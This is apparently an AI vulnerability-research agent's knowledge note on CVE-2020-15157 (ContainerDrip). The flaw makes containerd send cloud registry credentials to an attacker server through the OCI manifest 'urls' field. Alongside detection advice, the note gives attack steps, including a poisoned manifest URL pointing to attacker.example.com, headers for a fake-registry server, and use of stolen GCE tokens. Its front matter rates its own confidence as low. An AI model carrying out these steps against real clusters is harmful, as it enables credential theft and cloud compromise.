---
agent: vuln
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 48
single_source_claims: 20
uncited_claims: 28
confidence: low
from_proposal: 20261120-091326.json
---

# Container Registry Credential Exfiltration via OCI Manifest URL Redirection

## When it applies
- Auditing container runtimes (containerd, Docker, CRI-O, podman) that pull images from registries
- Reviewing OCI Image Spec implementations for handling of manifest layer URLs
- Investigating credential leakage in cloud environments using instance metadata tokens for registry authentication
- Analyzing HTTP client authentication retry logic that handles 401/407 challenges

## Root cause pattern
Container runtimes implement the optional OCI Image v2 Schema 2 `urls` field in layer objects, which allows specifying alternate download locations for layers. When a runtime follows these URLs to attacker-controlled servers, and the server responds with HTTP 401 plus registry-mimicking headers (Docker-Distribution-Api-Version, WWW-Authenticate), vulnerable runtimes resend the request with authentication credentials. This crosses a trust boundary: credentials intended for the legitimate registry are sent to arbitrary attacker domains. [d65ecfa8e139625d]

The vulnerability exists because:
1. The `urls` field is optional and rarely shown in examples, so developers implement it without security review
2. HTTP 401 authentication retry logic doesn't validate that the responding server is the originally-intended registry
3. Cloud instance metadata tokens (like GCE service account tokens) are used as registry credentials and leak across domain boundaries

## Investigation path

### Understanding the attack surface
1. **Read the OCI Image v2 Schema 2 Specification completely**, not just examples. The `urls` field in layer descriptor objects allows specifying arbitrary HTTP(S) URLs for layer downloads. This is the trust boundary where registry URLs can redirect to attacker domains. [d65ecfa8e139625d]
2. **Identify credential sources**: Trace where registry authentication credentials originate—environment variables (DOCKER_CONFIG), credential helpers, cloud instance metadata services (GCE, EC2, Azure IMDS). Cloud tokens are high-value because they often have broader permissions than registry-only credentials. [d65ecfa8e139625d]
3. **Check HTTP client authentication behavior**: Search runtime source for WWW-Authenticate and Proxy-Authenticate header handling. Look for code that constructs Authorization headers in response to 401/407 without validating the responding server's identity or domain. [d65ecfa8e139625d]

### Testing the vulnerability
4. **Write direct registry API scripts**: Use curl/bash to GET and PUT manifests via registry API (not docker push/pull). This lets you modify manifests to inject malicious `urls` fields pointing to attacker-controlled domains. [d65ecfa8e139625d]
5. **Set up attacker-controlled HTTPS server**: Deploy nginx or similar with valid TLS certificate on a domain you control. Configure it to respond with:
   - HTTP 401 status
   - `Docker-Distribution-Api-Version: registry/2.0` header
   - `WWW-Authenticate: Basic realm="Registry Realm"` header
   
   Monitor HTTP requests for Authorization headers. [d65ecfa8e139625d]
6. **Test runtime behavior**: Pull the poisoned image with different container runtimes and versions. Check:
   - Does the runtime follow the attacker URL?
   - Does it send credentials after receiving 401?
   - What credentials are sent (registry-specific or cloud instance tokens)?
   
   Containerd v1.2.x was vulnerable; v1.3.x was not. [d65ecfa8e139625d]
7. **Test in cloud environments**: Deploy on GKE (COS_CONTAINERD), EKS, or AKS with default service account configurations. Check if instance metadata tokens with elevated permissions (Project Editor, Contributor roles) are exfiltrated. [d65ecfa8e139625d]

### Confirming impact
8. **Capture credentials in logs**: Examine attacker server logs for Authorization headers. GCE tokens appear as `Basic` auth with `_token:ya29...` format. Test if these tokens work against cloud APIs. [d65ecfa8e139625d]
9. **Check OAuth scopes**: If cloud-platform scope is granted to node pools, stolen tokens have Project Editor permissions—confirm by attempting privileged cloud operations with the captured token. [d65ecfa8e139625d]

## Variant hypotheses
- **Other OCI-compliant runtimes**: Test Docker daemon, CRI-O, podman, buildah, skopeo for the same URL-following and credential-leakage behavior. [d65ecfa8e139625d]
- **Other OCI spec fields**: Check if `config.urls` or other URL fields in image manifests exhibit similar behavior.
- **Private registries with MITM**: If attacker can MITM manifest responses (corporate proxies, compromised networks), test whether they can inject `urls` fields into manifests for private images.
- **Other authentication challenges**: Test Proxy-Authenticate (407), Digest auth, Bearer token flows to see if runtimes leak credentials in those contexts.
- **Kubernetes image pull secrets**: Check if kubelet's image pull process with imagePullSecrets is vulnerable to the same redirection attack.

## Exploitation example: GKE cluster credential theft
1. Attacker publishes public container image to Docker Hub or GCR with manifest containing `"urls": ["https://attacker.example.com/layer.tar.gz"]`
2. Victim GKE cluster (running COS_CONTAINERD with containerd v1.2.x) pulls the image
3. Containerd follows the attacker URL, receives HTTP 401 with registry headers
4. Containerd resends request with Authorization header containing GCE Instance Service Account Token
5. Attacker captures token in format `_token:ya29...` with Project Editor permissions
6. Attacker uses token to access GCP APIs, enumerate resources, exfiltrate data [d65ecfa8e139625d]

## Detection ideas
- **Monitor container runtime network behavior**: Alert on HTTP requests from containerd/dockerd/cri-o processes to domains outside the configured registry list, especially if followed by Authorization headers. [d65ecfa8e139625d]
- **Manifest analysis**: Scan pulled manifests for `urls` fields pointing to external/untrusted domains. Block or alert on manifests with `urls` outside approved CDN/mirror lists.
- **HTTP 401 pattern**: Detect when container runtimes receive 401 responses during image pulls and resend with credentials—log the destination domain and check against registry whitelist.
- **Cloud token usage monitoring**: In GCP Cloud Logging, search `protoPayload.authenticationInfo.principalEmail` for GKE node service accounts with requests from unexpected IPs or geolocations. [d65ecfa8e139625d]
- **Registry API audit logs**: Monitor for manifest modifications adding `urls` fields to existing images, especially in shared/public repositories.

## Pitfalls
- **Not all runtimes are vulnerable**: Containerd v1.3.x+ includes fixes. Always test the specific runtime version deployed in your environment. [d65ecfa8e139625d]
- **Valid use cases exist**: CDNs and mirrors legitimately use the `urls` field. Don't block it entirely—validate that destination domains are approved.
- **TLS doesn't prevent exploitation**: The attacker server needs valid TLS to receive requests, but that's trivial with Let's Encrypt. Focus on domain validation, not just TLS presence. [d65ecfa8e139625d]
- **Scope determines impact**: GKE nodes with `cloud-platform` OAuth scope have Project Editor permissions, but nodes with only `devstorage.read_only` have limited access. Check actual scope configuration. [d65ecfa8e139625d]

## Takeaways
- When auditing container runtimes or HTTP clients that fetch resources from URLs in attacker-controllable data structures, verify that authentication credentials are only sent to the originally-intended domain, not to redirect targets or alternate URLs. Check for domain validation before Authorization header construction. [d65ecfa8e139625d]
- OCI Image Spec and other structured format specifications often contain optional fields not shown in examples—read the full spec text, not just sample manifests. Developers implement optional features without security review. [d65ecfa8e139625d]
- To find HTTP client credential leakage: grep for WWW-Authenticate/Proxy-Authenticate header parsing and trace to Authorization header construction. Check if there's a `validateDomain()` or similar call between receiving 401 and resending credentials. Look for `realm` validation against original URL. [d65ecfa8e139625d]
- In cloud environments, instance metadata tokens are bearer credentials with broad permissions. Trace where they're used (registry auth, API calls, kubectl) and verify they don't leak across trust boundaries like foreign URLs or error messages. [d65ecfa8e139625d]
- To test for variants: set up an HTTPS server returning 401 with auth challenge headers, point various clients at it (via manifest URLs, HTTP redirects, DNS rebinding), and monitor what credentials are sent. Test container runtimes, package managers (pip, npm, cargo), and update clients. [d65ecfa8e139625d]
- When a credential leak vulnerability is found in one subsystem (image pulls), check related operations that use the same credentials: `docker push`, `docker login`, credential helper invocations, kubelet authentication. The same HTTP client may be used across multiple features. [d65ecfa8e139625d]

## Sources
- d65ecfa8e139625d: https://darkbit.io/blog/cve-2020-15157-containerdrip (CVE-2020-15157 ContainerDrip: containerd v1.2.x credential leak via OCI manifest urls field to attacker-controlled server with 401 challenge, GKE GCE Instance Service Account Token exfiltration)
